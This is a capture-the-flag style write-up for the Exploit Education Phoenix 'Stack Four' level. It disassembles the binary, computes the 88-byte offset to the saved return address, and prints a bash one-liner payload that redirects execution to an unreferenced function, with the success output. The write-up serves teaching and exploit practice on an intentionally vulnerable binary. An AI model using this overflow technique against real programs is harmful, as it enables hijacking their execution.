# Exploit Education - Phoenix: Stack Four

## Binary Analysis
Disassembling `start_level`, `main`, and `complete_level` (`objdump -M intel -d ./stack-four`) reveals:
1. An unreferenced function `complete_level` located at **`0x40061d`**.
2. `main` calls `start_level` (`0x400635`), pushing the return address (`0x40068d`) onto the stack.
3. `start_level` allocates an `0x50`-byte (80-byte) stack frame and reads unbounded user input via `gets()` into a buffer starting at `[rbp-0x50]`.
4. With no local function pointer or target variable to overwrite, execution flow must be hijacked by overwriting the saved return address (`Saved RIP` at `[rbp+0x8]`).

## Offset & Little-Endian Address Encoding
- **Buffer to RBP:** `0x50` (80 bytes).
- **Saved RBP:** `0x08` (8 bytes).
- **Total Offset to Saved RIP:** `80 + 8 = 88 bytes` (`0x58`).
- **Target Address (`0x000000000040061d`):** Encoded as an 8-byte Little-Endian pointer: `\x1d\x06\x40\x00\x00\x00\x00\x00`.

## Exploitation
```bash
(printf 'A%.0s' {1..88}; printf '\x1d\x06\x40\x00\x00\x00\x00\x00') | ./stack-four
```

**Result:**
```text
and will be returning to 0x40061d
Congratulations, you've finished :-) Well done successfully changed/modified the return address
```
